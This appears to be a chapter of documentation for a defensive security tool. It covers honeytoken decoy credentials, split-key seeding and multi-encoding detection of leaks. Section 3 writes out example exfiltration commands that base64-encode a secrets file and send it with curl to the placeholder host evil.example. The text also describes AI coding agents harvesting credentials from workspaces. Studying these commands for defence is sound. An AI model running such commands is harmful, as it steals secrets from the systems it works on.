# Chapter 8: Honeytokens & Multi-Encoding DLP Tripwires

Every behavioral rule in Chapter 7 has to weigh context: *was that `curl` run by a human administrator or a webshell? Was `/etc/passwd` read by `ls -l` resolving usernames or by an attacker enumerating accounts?*

**Honeytokens change the game completely.** If you plant a realistic `/var/opt/runtime/.00-deploy.env` containing a syntactically valid Anthropic API key, a GitHub PAT, and a local PostgreSQL connection string, **how many legitimate system daemons or production microservices have a reason to open that file?**

Zero. Not one. Every non-self read, every `curl` command carrying that token (even piped through `base64` or `xxd`), every TCP probe against its loopback canary port, and every attempt to `rm` or `chmod` the decoy is an unambiguous, **zero-false-positive `suspicion = 1.0` alert**.

Better yet, Bowery's honeytoken engine (`crates/bowery-honeytokens`) was built for a threat landscape that includes **autonomous AI coding and offensive agents** (`claude`, `codex`, `cursor`, `aider`, `openhands`, `devin`)—tools that routinely grep workspaces for `.env` and `~/.aws/credentials`, ingest whatever secrets they find into their context window, and try to use them.

---

## 1. The Split-Key Honeychecker: Why One Rooted Box Reveals Zero Neighbors

A classic mistake when deploying decoy credentials across fifty servers is putting the same decoy list—or the same master generation key—onto every machine. The moment an intelligent adversary roots Server 1 and inspects `/var/lib/bowery`, they can compute the exact decoy filenames and secret strings sitting on Servers 2 through 50 and tiptoe around all of them.

Bowery defeats cross-host enumeration using **Split-Key Honeychecker isolation**:

```text
  OPERATOR LAPTOP (OFFLINE)                                     MONITORED SERVERS
┌───────────────────────────────────┐
│ ~/.bowery/honeytoken-master.seed  │
│ (256-bit OrgMasterSeed, 0600)     │
│ NEVER copied to any server!       │
└─────────┬───────────────┬─────────┘
          │               │
          │ HMAC-SHA256(master, "bowery/ht-host/v1\0" || web1_fp)
          ▼               │               ┌────────────────────────────────────────────┐
   web-1 HostSeed ────────┼──────────────►│ web-1 (/var/lib/bowery/honeytoken.seed)    │
                          │               │ Synthesizes web-1's lures via HKDF-SHA256. │
                          │               │ Knows ZERO decoys belonging to db-1!       │
                          │               └────────────────────────────────────────────┘
                          │
                          │ HMAC-SHA256(master, "bowery/ht-host/v1\0" || db1_fp)
                          ▼               ┌────────────────────────────────────────────┐
                   db-1 HostSeed ────────►│ db-1  (/var/lib/bowery/honeytoken.seed)    │
                                          │ Synthesizes db-1's lures via HKDF-SHA256.  │
                                          └────────────────────────────────────────────┘
```

Let's set up split-key seeds for two hosts right now:

```bash
# 1. Once, on your workstation — generate your offline organization master seed:
$ bowery honeytokens init-master --out ~/.bowery/honeytoken-master.seed

# 2. Derive a host-scoped 0600 seed for web-1 from its 64-hex fingerprint:
$ bowery honeytokens derive-host-seed \
    --master ~/.bowery/honeytoken-master.seed \
    --agent-fp 25781c94907396bd... \
    --out /tmp/web-1.honeytoken.seed

# 3. Copy ONLY the scoped seed to web-1 and shred the temporary copy:
$ scp /tmp/web-1.honeytoken.seed root@web-1:/var/lib/bowery/honeytoken.seed
$ ssh root@web-1 'chmod 0600 /var/lib/bowery/honeytoken.seed && chown root:root /var/lib/bowery/honeytoken.seed'
$ shred -u /tmp/web-1.honeytoken.seed
```

*(Running a single host or homelab and don't care about cross-host seed derivation yet? Skip all three commands above—if `/var/lib/bowery/honeytoken.seed` doesn't exist when `[honeytokens] enabled = true`, `bowery-agent` generates a fresh random `0600` host seed automatically on first boot!)*

And what if an operator runs `SELECT * FROM bowery_honeytokens` across the fleet? Neither `baseline.db` nor the SQL table **ever** stores or prints raw decoy credentials—only a blinded SHA-256 digest (`SHA-256("bowery/ht-blind/v1\0" || token)`), so querying your honeytoken inventory can never leak live trap values.

---

## 2. Ten High-Flatness Credential Templates & Anti-Enumeration Tricks

Reasoning LLMs and experienced human pentesters look for obvious honeypot tells: files sitting inside `/var/lib/bowery-honeytokens/`, files whose `mtime` matches the exact second the monitoring daemon booted, or malformed random strings with statistical modulo bias.

Bowery's lure synthesizer (`templates.rs`) neutralizes all of them:
- **Inconspicuous FHS Placement**: Preset decoys default to **`/var/opt/runtime`** with mode `0644` (world-readable on purpose, so non-root web shells and coding agents can read them and swallow the bait!). `/etc/bowery/agent.toml` is auto-locked to `0600` (`O_NOFOLLOW`), and any attempt by an unprivileged user to `cat /etc/bowery/agent.toml` to check where lures live trips `sys_enter_openat` *before* kernel `-EACCES`, firing **`recon.read_bowery_config` (`0.95`)**!
- **Organic Backdated Timestamps**: Every deployed lure file has its `atime` and `mtime` deterministically backdated between **3 and 45 days** into the past, and its kernel inode is inserted into `HONEYTOKEN_INODES` *before* the atomic `rename()` puts the filename in place (zero race window!).
- **First-256-Byte, JSON-Safe Flatness**: Rejection-sampled HKDF streams guarantee zero statistical modulo bias. Primary tokens always appear in the **first 256 bytes** of the file (even `kubeconfig` puts `users:` above `clusters:` so `head -n 10` or truncated AI `read_file` tool previews always ingest the secret!), and exclude whitespace and `" \ / < > &` so JSON/YAML/shell escaping never mutates a character.

### Choosing Presets and Custom Boundary Lures

You can enable one of three built-in `preset` bundles—`"breadcrumb"` (spans first `.00-...`, middle `credentials`, and last `z_...` entries of `ls -la`), `"workstation"`, or `"server"`—and layer custom `[[honeytokens.lures]]` right next to your real repositories:

```toml
# /etc/bowery/agent.toml
[honeytokens]
enabled            = true
seed_path          = "/var/lib/bowery/honeytoken.seed"
lures_dir          = "/var/opt/runtime"
preset             = "server"             # .00-deploy.env, kubeconfig, z_k8s_bootstrap_secret.yaml, .pgpass, id_ed25519_deploy
response           = "poison-and-alert"   # or "poison-and-kill" / "deny-and-kill"
rotation_interval  = "24h"                # Automatic +-10% per-host jitter
rotation_grace     = "2h"                 # Keeps epoch-1 active in DLP screener across scheduled rotations
burned_retention   = "24h"                # Watches stolen/rotated tokens for 24h post-hit
rotate_on_hit      = true                 # Immediately roll tripped decoy to epoch + 1
env_hint           = "prod-payments"
canary_listen_addr = "127.0.0.1:15432"    # Loopback-only HTTP 401 canary embedded in .env / kubeconfig / .pgpass

# Plant custom decoys where developers, CI jobs, or attackers hunt:
[[honeytokens.lures]]
id       = "payments-dotenv"
path     = "/opt/payments-api/.00-deploy.env"
template = "dot-env"
mode     = 0o644

[[honeytokens.lures]]
id       = "ci-github-creds"
path     = "/srv/runner/.git-credentials"
template = "github-pat"

[[honeytokens.lures]]
id       = "bastion-ssh-include"
path     = "/etc/ssh/ssh_config.d/99-corp-bastion.conf"
template = "ssh-config-host"
```

> **Note on Systemd Sandboxing (`ReadWritePaths`):** `bowery-agent.service` permits writes to `/var/opt` out of the box (`ReadWritePaths=... -/var/opt`). If you place custom lures under `/opt/payments-api` or `/srv/runner`, grant systemd write access via a quick drop-in (`/etc/systemd/system/bowery-agent.service.d/lures.conf`) containing `ReadWritePaths=-/opt/payments-api -/srv/runner`.

All ten available `template` types: `"aws-credentials"`, `"dot-env"`, `"anthropic-api-key"`, `"github-pat"`, `"gitlab-pat"`, `"k8s-secret-manifest"` (tracks *both* the YAML key name `VAULT_BOOTSTRAP_...` for `yq` enumerators and the JWT value!), `"k8s-kubeconfig"`, `"pg-pass"`, `"ssh-config-host"`, and `"ssh-private-key"`.

---

## 3. The 5-Encoding Aho-Corasick DFA: Catching `base64` Exfiltration in One Pass

Suppose an attacker avoids using a decoy API key locally and instead runs:

```bash
$ tar -czf - /opt/payments-api/.00-deploy.env | base64 -w0 | curl -X POST -d @- https://evil.example/collect
# or simpler:
$ curl "https://evil.example/?d=$(cat /opt/payments-api/.00-deploy.env | base64 -w0)"
```

Most DLP tools try to heuristically spot and decode Base64 blobs on command lines—which fails the moment the secret sits inside a larger JSON object or environment dump where byte alignment shifts the Base64 characters!

Think about how Base64 works: every 3 raw bytes become 4 ASCII characters. That means a 48-byte token embedded *anywhere* inside a 100 KB file can appear in **at most three possible Base64 character spellings**, depending on `byte_offset mod 3` (`Phase 0`, `Phase 1`, or `Phase 2`)!

Bowery pre-computes all **five encoding families**—`raw` ASCII, `base64-phase0`, `base64-phase1`, `base64-phase2` (both standard `+/` and URL-safe `-_`), and `hex-lower`/`hex-upper`—for every `Active`, `Grace`, `Burned`, and `PeerHost` token, compiling all of them into a **single immutable `AhoCorasickKind::DFA`**.

In a single linear `O(n)` byte pass over `ProcessExec.args`—at the **very top of the pipeline, before SQLite, before logs, and before LLM prompts**:
1. It fires **`honeytoken.token_used_in_exec` (`1.00`)** (or **`honeytoken.fleet_replay` (`1.00`)** if the token came from a peer host configured under `[[honeytokens.peers]]`!).
2. It overwrites the matched bytes in-place with **`<REDACTED:honeytoken:25781c949073:payments-dotenv:gen-1>`** so your own `bowery_events` table and email digests never leak decoy values.

---

## 4. Watching All Four Tripwires Work Live

Once `bowery-agent` restarts with `[honeytokens] enabled = true`, let's test each tripwire safely in `"poison-and-alert"` mode and watch what happens:

```bash
# 1. Tripwire A — Read a decoy file:
$ head -n 1 /var/opt/runtime/.00-deploy.env >/dev/null
# -> Fires `honeytoken.file_read` (1.00), classifies actor (e.g., `interactive_shell` or `ai_agent_harness`),
#    increments `hits` to 1, and rotates `.00-deploy.env` immediately to epoch 2!

# 2. Tripwire B — Probe the loopback canary service embedded in .00-deploy.env / kubeconfig:
$ curl -i http://127.0.0.1:15432/v1/status
HTTP/1.1 401 Unauthorized
Content-Type: application/json

{"error":"unauthorized","debug_trace_token":"sk-ant-api03-9LmQ2..."}
# -> Attributes your `curl` PID via /proc/net/tcp socket inode, poisons its output with a live tracked token,
#    and fires `honeytoken.canary_connect` (1.00)!

# 3. Tripwire C — Try to delete a decoy to cover your tracks:
$ sudo rm /var/opt/runtime/z_k8s_bootstrap_secret.yaml
$ ls -l /var/opt/runtime/z_k8s_bootstrap_secret.yaml
-rw-r--r-- 1 root root 614 Nov 12 09:14 /var/opt/runtime/z_k8s_bootstrap_secret.yaml
# -> `inotify` catches the unlink within milliseconds, fires `honeytoken.tampered` (1.00),
#    and atomically self-heals a brand-new `epoch + 1` backdated file back onto disk!
```

Now inspect your fleet's decoy posture via SQL:

```bash
$ bowery exec sql --fanout ... --format table \
    --sql "SELECT _agent_name, lure_id, template, epoch, response_mode, kernel_lsm, hits, status
           FROM bowery_honeytokens ORDER BY hits DESC, lure_id"
```

```text
_agent_name  lure_id                  template             epoch  response_mode     kernel_lsm  hits  status
-----------  -----------------------  -------------------  -----  ----------------  ----------  ----  ------
otter1       dot_env_breadcrumb       dot-env              2      poison-and-alert  1           1     active
otter1       k8s_bootstrap_secret     k8s-secret-manifest  2      poison-and-alert  1           1     active
otter1       payments-dotenv          dot-env              1      poison-and-alert  1           0     active
```

### Escalating Containment: `poison-and-alert` → `poison-and-kill` → `deny-and-kill`

When you are ready to move from silent deception to instant active containment, flip `[honeytokens] response`:
- **`"poison-and-alert"` (default)**: Lets the read succeed (poisoning the intruder's or rogue LLM's context), rotates the lure, and alerts at `1.0`. Never kills processes.
- **`"poison-and-kill"`**: Lets the initial file read succeed, and the instant any process *uses* the token in `exec` or connects to `canary_listen_addr`, terminates that PID via race-free `pidfd` `SIGKILL` and writes a signed `AuditEnvelope`.
- **`"deny-and-kill"`**: On BPF-LSM hosts (`lsm/file_open`, with `CAP_MAC_ADMIN` + `CAP_SYS_ADMIN`), **blocks the `openat` syscall inside the kernel with `-EACCES`** so zero bytes are read—*even by a root-owned container process*—alerts at `1.0`, and immediately `pidfd` `SIGKILL`s the reader! (On non-LSM ARM/Pi kernels, it degrades gracefully to userspace `pidfd` `SIGKILL` + `1.0` alert.)
